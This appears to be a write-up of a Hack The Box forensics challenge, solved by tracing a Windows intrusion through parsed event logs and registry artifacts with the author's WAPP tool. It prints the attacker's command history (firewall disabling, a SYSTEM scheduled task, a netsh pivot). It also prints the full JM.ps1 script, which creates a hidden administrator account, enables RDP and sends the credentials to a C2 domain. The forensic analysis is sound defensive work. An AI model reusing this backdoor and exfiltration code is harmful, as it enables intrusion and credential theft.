---
classes: wide
---


## Using WAPP to Solve Hack The Box CTF: HOLMES - The Enduring Echoes

You can play the challenge [here](https://app.hackthebox.com/sherlocks/Holmes%25202025%25203%253A%2520The%2520Enduring%2520Echo).

*The Enduring Echoes* is a straightforward forensics challenge. The provided files are a Windows acquisition collected using KAPE.

For this challenge, we are going to use a tool I developed:
[Windows Forensic Artefact Parser Project (WAPP)](https://github.com/youhgo/wfapp)

It is an all-in-one Docker-based solution designed to provide a fast, simple, and reliable way to parse forensic artifacts. Feel free to check it out!

## Step 1: Ingestion

The CTF provides a KAPE collection archive.

WAPP is developed for DFIR-ORC, but it is fully compatible with KAPE result archives!

Let's start the ingestion. We will use the GUI since there is only one archive, with the default profile.

![GUI_ingestion](/Images/ingest_archive.png)

It shouldn't take long (~10 minutes on a workstation) to parse everything (processing time depends on your computing power).

## The Enduring Echoes

Processing is finished! Let's open the `parsed_for_human` folder.

The `parsed_for_human` folder contains 90% of all relevant artifacts, parsed into a human-friendly format so you can immediately find what you need.

```bash
ls parsed_for_human
4624.csv  local_rdp.csv              ogre_bam_dam.csv                   ogre_mft.csv             ogre_scheduled_tasks.csv                  ogre_srum_vfuprov.csv               remote_rdp.csv           windefender_1117.csv
4625.csv  ogre_activity_cache.csv    ogre_browser_download_history.csv  ogre_mui_cache.csv       ogre_services_control_set.csv             ogre_srum_wpn_provider.csv          scheduled_tasks_xml.csv  windefender_logs.csv
4648.csv  ogre_amcache_driver.csv    ogre_browser_history.csv           ogre_network_config.csv  ogre_shellbags.csv                        ogre_subject_interface_package.csv  script_powershell.csv    wmi.csv
4672.csv  ogre_amcache_file.csv      ogre_clsid.csv                     ogre_pending_rename.csv  ogre_srum_application_resources.csv       ogre_user_profile.csv               small_timeline.csv       wmi_failure.csv
4688.csv  ogre_amcache_program.csv   ogre_hive.csv                      ogre_prefetch.csv        ogre_srum_app_timeline.csv                ogre_x509_cert.csv                  tscheduler.csv
7045.csv  ogre_app_compat_cache.csv  ogre_ie_webcache_history.csv       ogre_reg_autoruns.csv    ogre_srum_network_connectivity_usage.csv  powershell_console_history.csv      user_modification.csv
bits.csv  ogre_backup_exclude.csv    ogre_lnk.csv                       ogre_reg_systeminfo.csv  ogre_srum_network_data_usage.csv          powershell.csv                      usnjrnl_kape.csv
```
### Question 1: What was the first (non cd) command executed by the attacker on the host? (string)

The question already gives us a hint here: "what command"?

How can an attacker execute remote commands on a Windows system, and how does it work? Let's check the obvious possibilities first:
- CMD
- Service creation
- WMI
- PowerShell

First, let's check `7045.csv`, which lists all services created on the machine—a technique frequently used by attackers to execute remote code. Unfortunately, there is nothing suspicious here.

Next, let's check the usage of `cmd.exe` by searching inside `4688.csv`.

> **Note:** Event ID 4688 logs whenever a process is created on the system. It can also include command-line arguments depending on the logging policy.

We get a lot of hits!

```bash
rg -i "cmd.exe" 4688.csv

2025-08-20|17:38:40|4688|HEISEN-9-WS-6$|-|C:\Windows\System32\cmd.exe|C:\Windows\System32\conhost.exe|\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1
2025-08-24|22:44:27|4688|HEISEN-9-WS-6$|-|C:\Program Files\VMware\VMware Tools\vmtoolsd.exe|C:\Windows\System32\cmd.exe|"C:\Windows\system32\cmd.exe /c """"C:\Program Files\VMware\VMware Tools\poweron-vm-default.bat"""""
2025-08-24|22:44:27|4688|HEISEN-9-WS-6$|-|C:\Windows\System32\cmd.exe|C:\Windows\System32\conhost.exe|\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1
2025-08-24|22:50:58|4688|HEISEN-9-WS-6$|Werni|C:\Windows\System32\wbem\WmiPrvSE.exe|C:\Windows\System32\cmd.exe|cmd.exe /Q /c cd \ 1> \\127.0.0.1\ADMIN$\__1756075857.955773 2>&1
2025-08-24|22:50:58|4688|Werni|-|C:\Windows\System32\cmd.exe|C:\Windows\System32\conhost.exe|\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1
```

Interesting! So how can we differentiate between legitimate entries and malicious ones?

Some entries show very suspicious behavior:
- **Parent process:** `WmiPrvSE.exe`
- **Output redirection:** `1> \\127.0.0.1\ADMIN$\__1756075857.955773 2>&1`

This pattern is typical of tools like Impacket's `wmiexec.py`. Let's break it down:
- `1>` redirects standard output (`stdout`).
- `2>&1` redirects standard error (`stderr`) to `stdout`.
- `\\127.0.0.1\ADMIN$` is the administrative share (`C:\Windows`) on the local machine, accessed via the loopback network path.
- `__1756075857.955773` is a temporary file where the command output is written. The tool writes the output to a temporary file on the target's admin share, reads it back remotely via SMB, and then deletes it.

As we can see, many commands were executed and we can trace all of them! Let's build a command history (irrelevant lines removed):

```bash
rg -No 'cmd\.exe /Q /c (.*?) 1> \\\\127\.0\.0\.1\\ADMIN\$\\__' -r '$1' 4688.csv | sed 's/""/"/g'
cd
systeminfo
type known_hosts
cmd /C "echo 10.129.242.110 NapoleonsBlackPearl.htb >> C:\Windows\System32\drivers\etc\hosts"
type C:\Windows\System32\drivers\etc\hosts
schtasks /create /tn "SysHelper Update" /tr "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Users\Werni\Appdata\Local\JM.ps1" /sc minute /mo 2 /ru SYSTEM /f
netsh advfirewall set allprofiles state off
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WinHttpAutoProxySvc" /v Start /t REG_DWORD /d 3 /f
.\proxy.bat
rm .\proxy.bat
del .\proxy.bat
```

We have our answer from `cmd.exe /Q /c systeminfo 1> \\127.0.0.1\ADMIN$\__1756075857.955773 2>&1`:

> **Answer:** `systeminfo`

---

### Question 2: Which parent process (full path) spawned the attacker’s commands? (C:\FOLDER\PATH\FILE.ext)

As we saw earlier, the parent process is `C:\Windows\System32\wbem\WmiPrvSE.exe`.

```bash
head -1 4688.csv
Date|Time|event_code|subject_user_name|target_user_name|parent_process_name|new_process_name|command_line
[...]
2025-08-24|22:50:58|4688|HEISEN-9-WS-6$|Werni|C:\Windows\System32\wbem\WmiPrvSE.exe|C:\Windows\System32\cmd.exe|cmd.exe /Q /c cd \ 1> \\127.0.0.1\ADMIN$\__1756075857.955773 2>&1
```

> **Answer:** `C:\Windows\System32\wbem\WmiPrvSE.exe`

---

### Question 3: Which remote-execution tool was most likely used for the attack? (filename.ext)

As noted earlier, this command pattern is the signature of Impacket's WMI execution tool.

> **Answer:** `wmiexec.py`

---

### Question 4: What was the attacker’s IP address? (IPv4 address)

We have multiple options to find the answer here.

First, in the attacker command history we just extracted, there is an entry executed under the `Werni` user that adds a local `hosts` entry mapping `NapoleonsBlackPearl.htb` to `10.129.242.110` in `C:\Windows\System32\drivers\etc\hosts`, allowing the compromised host to resolve the attacker's C2 server:

```text
2025-08-24|23:00:15|4688|HEISEN-9-WS-6$|Werni|C:\Windows\System32\wbem\WmiPrvSE.exe|C:\Windows\System32\cmd.exe|"cmd.exe /Q /c cmd /C ""echo 10.129.242.110 NapoleonsBlackPearl.htb >> C:\Windows\System32\drivers\etc\hosts"" 1> \\127.0.0.1\ADMIN$\__1756075857.955773 2>&1"
```

Since we know the attacker is using the `Werni` account to execute remote commands, let's check Event ID 4624 (logon events) to confirm the source IP address:

```bash
rg -i "2025-08-24\|((23:00:..)|(22:5.:..))"
2025-08-24|22:56:58|4624|-|Werni|10.129.242.110|36756|3
2025-08-24|22:58:58|4624|-|Werni|10.129.242.110|35072|3
2025-08-24|22:59:28|4624|HEISEN-9-WS-6$|SYSTEM|-|-|5
2025-08-24|23:00:10|4624|HEISEN-9-WS-6$|SYSTEM|-|-|5
2025-08-24|23:00:11|4624|HEISEN-9-WS-6$|SYSTEM|-|-|5
2025-08-24|23:00:32|4624|-|Werni|10.129.242.110|56570|3
2025-08-24|23:00:32|4624|-|Werni|10.129.242.110|43132|3
```

The source IP is `10.129.242.110` with Logon Type `3` (Network logon, typical of SMB/WMI), matching the IP added to the `hosts` file. This confirms it is the attacker's IP address.

> **Answer:** `10.129.242.110`

---

### Question 5: What is the first element in the attacker’s sequence of persistence mechanisms? (string)

How can an attacker establish persistence on a Windows system? Let's check the usual Windows persistence mechanisms first:
- Registry keys
- Service creation
- WMI
- Scheduled tasks
- GPO


We can find an entry in schtacks: 

```bash
rg -iaN "2025-08-24" scheduled_tasks_xml.csv
2025-08-24|16:03:50|SysHelper Update|HEISEN-9-WS-6\Werni|S-1-5-18|LeastPrivilege|powershell|-ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Users\Werni\Appdata\Local\JM.ps1|TimeTrigger(2025-08-24T16:03:00)|/python-docker/shared_files/work/htb/echoes_2026-12-23T08:16:28/extracted/extracted_raw/C/Windows/System32/Tasks/SysHelper Update
```

It matches our attacker command history, there is a command using `schtasks`:

```powershell

cmd.exe /Q /c schtasks /create /tn ""SysHelper Update"" /tr ""powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Users\Werni\Appdata\Local\JM.ps1"" /sc minute /mo 2 /ru SYSTEM /f 1> \\127.0.0.1\ADMIN$\__1756076432.886685 2>&1

```

We found our persistence mechanism: a scheduled task named `SysHelper Update` that executes the PowerShell script `C:\Users\Werni\Appdata\Local\JM.ps1`.

> **Answer:** `SysHelper Update`

---

### Question 6: Identify the script executed by the persistence mechanism. (C:\FOLDER\PATH\FILE.ext)

As seen just above, the scheduled task executes `JM.ps1`.

> **Answer:** `C:\Users\Werni\Appdata\Local\JM.ps1`

---

### Question 7: What local account did the attacker create? (string)

On Windows, how do we retrieve information about local users?

We can check the SAM database:
> The Windows SAM (Security Accounts Manager) hive is a registry file that stores configuration and security information for local user accounts and password hashes on a Windows system.

We can also check the Security EVTX logs:
- **Event ID 4720:** A user account was created.
- **Event ID 4722 / 4724 / 4738:** A user account was enabled, had a password reset attempted, or was changed.
- **Event ID 4732:** A member was added to a security-enabled local group.

WAPP parses these artifacts into:
- `ogre_results/htb/reg_keys/SAM.hive.jsonl`: Raw jsonl dump of the SAM registry hive.
- `user_modification.csv`: Tracks user account modifications.
- `ogre_hive.csv`: Concat all hives (System, Security, Sam, Software, etc.) in one accessible file.

We can search `user_modification.csv` and `ogre_hive.csv` for any newly created users around the timestamp of the command executions:

```bash
# user_modification.csv
Date|Time|event_code|info|TargetUserName|SubjectUserName|TargetDomainName|TargetSid|SamAccountName|PasswordLastSet
2025-08-24|23:05:09|4720|User Account Created|svc_netupd|HEISEN-9-WS-6$|HEISEN-9-WS-6|S-1-5-21-3871582759-1638593395-315824688-1003|svc_netupd|%%1794
2025-08-24|23:05:09|4722|User Account Enabled|svc_netupd|HEISEN-9-WS-6$|HEISEN-9-WS-6|S-1-5-21-3871582759-1638593395-315824688-1003||
2025-08-24|23:05:09|4738|User Account Changed|svc_netupd|HEISEN-9-WS-6$|HEISEN-9-WS-6|S-1-5-21-3871582759-1638593395-315824688-1003|svc_netupd|%%1794
2025-08-24|23:05:09|4738|User Account Changed|svc_netupd|HEISEN-9-WS-6$|HEISEN-9-WS-6|S-1-5-21-3871582759-1638593395-315824688-1003|-|-
2025-08-24|23:05:09|4724|Password Reset Attempt|svc_netupd|HEISEN-9-WS-6$|HEISEN-9-WS-6|S-1-5-21-3871582759-1638593395-315824688-1003||

# ogre_hive.csv
2025-08-24|23:05:09.757919|\\HKLM\\Sam\SAM\Domains\Account\Users\Names\svc_netupd|Default|1003(unknown)|0x|path: \\HKLM\\Sam\SAM\Domains\Account\Users\Names\svc_netupd - name: Default|
```

We find a match for the creation of the user `svc_netupd`, and the timestamp aligns with the execution of `JM.ps1`:

```bash
2025-08-24|23:05:01|4688|4688|HEISEN-9-WS-6$|-|C:\Windows\System32\svchost.exe|C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe|"""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.EXE"" -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Users\Werni\Appdata\Local\JM.ps1"
```

WAPP also extracts collected scripts into the `parsed/scripts/` directory, where we can inspect `JM.ps1`:

```bash
find ~+
/home/hro/Documents/shared_results/work/htb/echoes_2026-12-23T08:16:28/parsed/scripts/powershell/JM.ps1
```

Let's analyze its contents:

```powershell
cat JM.ps1
# List of potential usernames
$usernames = @("svc_netupd", "svc_dns", "sys_helper", "WinTelemetry", "UpdaterSvc")

# Check for existing user
$existing = $usernames | Where-Object {
    Get-LocalUser -Name $_ -ErrorAction SilentlyContinue
}

# If none exist, create a new one
if (-not $existing) {
    $newUser = Get-Random -InputObject $usernames
    $timestamp = (Get-Date).ToString("yyyyMMddHHmmss")
    $password = "Watson_$timestamp"

    $securePass = ConvertTo-SecureString $password -AsPlainText -Force

    New-LocalUser -Name $newUser -Password $securePass -FullName "Windows Update Helper" -Description "System-managed service account"
    Add-LocalGroupMember -Group "Administrators" -Member $newUser
    Add-LocalGroupMember -Group "Remote Desktop Users" -Member $newUser

    # Enable RDP
    Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name "fDenyTSConnections" -Value 0
    Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
    Invoke-WebRequest -Uri "http://NapoleonsBlackPearl.htb/Exchange?data=$([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("$newUser|$password")))" -UseBasicParsing -ErrorAction SilentlyContinue | Out-Null
}
```

The attacker was nice enough to leave comments in the script! Here is what it does step by step:

1. Checks if a username from a predefined list already exists:
```powershell
# List of potential usernames
$usernames = @("svc_netupd", "svc_dns", "sys_helper", "WinTelemetry", "UpdaterSvc")

# Check for existing user
$existing = $usernames | Where-Object {
    Get-LocalUser -Name $_ -ErrorAction SilentlyContinue
}
```

2. If none exist, it picks one at random, creates the user, and adds it to the `Administrators` and `Remote Desktop Users` groups:
```powershell
# If none exist, create a new one
if (-not $existing) {
    $newUser = Get-Random -InputObject $usernames
    $timestamp = (Get-Date).ToString("yyyyMMddHHmmss")
    $password = "Watson_$timestamp"

    $securePass = ConvertTo-SecureString $password -AsPlainText -Force

    New-LocalUser -Name $newUser -Password $securePass -FullName "Windows Update Helper" -Description "System-managed service account"
    Add-LocalGroupMember -Group "Administrators" -Member $newUser
    Add-LocalGroupMember -Group "Remote Desktop Users" -Member $newUser
```

3. Then it enables RDP access:
```powershell
    # Enable RDP
    Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name "fDenyTSConnections" -Value 0
    Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
```

4. Finally, it sends the credentials of the created user to the C2 domain `NapoleonsBlackPearl.htb`:
```powershell
    Invoke-WebRequest -Uri "http://NapoleonsBlackPearl.htb/Exchange?data=$([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("$newUser|$password")))" -UseBasicParsing -ErrorAction SilentlyContinue | Out-Null
```

The possible usernames in the script are:
```powershell
$usernames = @("svc_netupd", "svc_dns", "sys_helper", "WinTelemetry", "UpdaterSvc")
```

As we saw earlier in the SAM hive and Security event logs, the created account was `svc_netupd`.

> **Answer:** `svc_netupd`

---

### Question 8: What domain name did the attacker use for credential exfiltration? (domain)

As seen in the `JM.ps1` script:

```powershell
Invoke-WebRequest -Uri "http://NapoleonsBlackPearl.htb/Exchange?data=$([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("$newUser|$password")))" -UseBasicParsing -ErrorAction SilentlyContinue | Out-Null
```

> **Answer:** `NapoleonsBlackPearl`

---

### Question 9: What password did the attacker’s script generate for the newly created user? (string)

Let's look at the code that generates the password:

```powershell
$timestamp = (Get-Date).ToString("yyyyMMddHHmmss")
$password = "Watson_$timestamp"
```

The script uses the `Get-Date` cmdlet to retrieve the current timestamp and concatenates it to the string `Watson_`.

Let's check the `Get-Date` documentation from Microsoft:

```text
The Get-Date cmdlet gets a DateTime object that represents the current date or a date that you specify. [...]
```

> **Important:** Still from the Microsoft documentation:
> ```text
> Example 10: Return a date value interpreted as UTC
> [...]
> For the example, this machine is set to Pacific Standard Time. By default, Get-Date returns values for that timezone.
> ```

Here is the catch: WAPP parses timestamps in UTC, whereas `Get-Date` returns the local system time.

From our logs, the user creation occurred at `23:05:09` UTC:

```bash
2025-08-24|23:05:09|4720|User Account Created|svc_netupd|HEISEN-9-WS-6$|HEISEN-9-WS-6|
```

We therefore need to check the machine's timezone configuration. On Windows, this is stored in the `SYSTEM` registry hive under `TimeZoneInformation`:

```bash
rg -i "TimezoneInformation" SYSTEM_yarp.jsonl | jq
rg -i "TimezoneInformation" ogre_hive.csv | cut -d '|' -f3,4,6
\\HKLM\\System\ControlSet001\Control\TimeZoneInformation|ActiveTimeBias|420
\\HKLM\\System\ControlSet001\Control\TimeZoneInformation|Bias|480
\\HKLM\\System\ControlSet001\Control\TimeZoneInformation|DaylightBias|4294967236
\\HKLM\\System\ControlSet001\Control\TimeZoneInformation|DynamicDaylightTimeDisabled|0
\\HKLM\\System\ControlSet001\Control\TimeZoneInformation|StandardBias|0
\\HKLM\\System\ControlSet001\Control\TimeZoneInformation|TimeZoneKeyName|Pacific Standard Time
```

Key information found here:
- `TimeZoneKeyName` = `Pacific Standard Time` — Reference name for the time zone in Windows.
- `Bias` = `480` — Base offset in standard (winter) time: 480 minutes (8 hours).
- `DaylightBias` = `4294967236` — `-60` minutes represented as an unsigned 32-bit integer (daylight saving time).
- `ActiveTimeBias` = `420` — Currently active offset in minutes (`480 - 60`).

The system is therefore configured for the Pacific time zone with daylight saving time active at the time of collection.

The timezone of the machine at the time of collection was **UTC-7**.

Subtracting 7 hours (420 minutes) from `23:05:09` gives `16:05:09`. Formatted as `yyyyMMddHHmmss`, the timestamp is `20250824160509`.

> **Answer:** `Watson_20250824160509`

---

### Question 10: What was the IP address of the internal system the attacker pivoted to? (IPv4 address)

Let's continue reviewing the attacker's command history:

```bash
2025-08-24|23:10:05|4688|Werni|-|C:\Windows\System32\cmd.exe|C:\Windows\System32\netsh.exe|netsh  interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=9999 connectaddress=192.168.1.101 connectport=22
```

This is straightforward: the command configures a port forwarding rule on the local Windows machine using `netsh` to redirect all incoming TCP traffic on port `9999` to the remote host at `192.168.1.101` on port `22`.

> **Answer:** `192.168.1.101`

---

### Question 11: Which TCP port on the victim was forwarded to enable the pivot? (port 0–65565)

We already found this information in the `netsh` command above.

> **Answer:** `9999`

---

### Question 12: What is the full registry path that stores persistent IPv4→IPv4 TCP listener-to-target mappings? (HKLM\…\…)

Let's search for the `portproxy` configuration in the parsed registry keys:

```bash
rg -iaN "portproxy" ogre_hive.csv
2025-08-24|23:10:05.836059|\\HKLM\\System\ControlSet001\Services\PortProxy\v4tov4\tcp|0.0.0.0/9999|REG_SZ|192.168.1.101/22|path: \\HKLM\\System\ControlSet001\Services\PortProxy\v4tov4\tcp - name: 0.0.0.0/9999|
2025-08-24|23:10:05.836059|\\HKLM\\System\ControlSet001\Services\PortProxy\v4tov4|Default|REG_NONE||path: \\HKLM\\System\ControlSet001\Services\PortProxy\v4tov4 - name: Default|
2025-08-24|23:10:05.836059|\\HKLM\\System\ControlSet001\Services\PortProxy|Default|REG_NONE||path: \\HKLM\\System\ControlSet001\Services\PortProxy - name: Default|
```

This registry key comes from the `SYSTEM` hive. Keep in mind that `ControlSet001` and `ControlSet002` map to `CurrentControlSet` on a live system.

> **Answer:** `HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4\tcp`

---

### Question 13: Before the attack, the administrator configured Windows to capture command line details in the event logs. What command did they run to achieve this? (command)

Let's check the Administrator's PowerShell history in `powershell_console_history.csv` provided by WAPP:

```bash
cat powershell_console_history.csv | cut -d "|" -f 1,2,3
User|LineNumber|Command
[...]
Administrator|36|"auditpol /set /subcategory:""Process Creation"" /success:enable"
Administrator|37|"reg add ""HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit"" /v ProcessCreationIncludeCmdLine_Enabled /t REG_DWORD /d 1 /f"
[...]
```

The command is straightforward, enabling `ProcessCreationIncludeCmdLine_Enabled` via the registry:

> **Answer:** `reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled /t REG_DWORD /d 1 /f`

---

## Conclusion

Using [WAPP](https://github.com/youhgo/wfapp), we were able to easily parse all the evidence provided by KAPE.

The clean, human-readable output format gave us straightforward visibility into the artifacts, allowing us to quickly locate everything we needed.

This was a really nice and fun forensics challenge, especially since few CTFs come this close to a real-world investigation. Thanks, HTB!
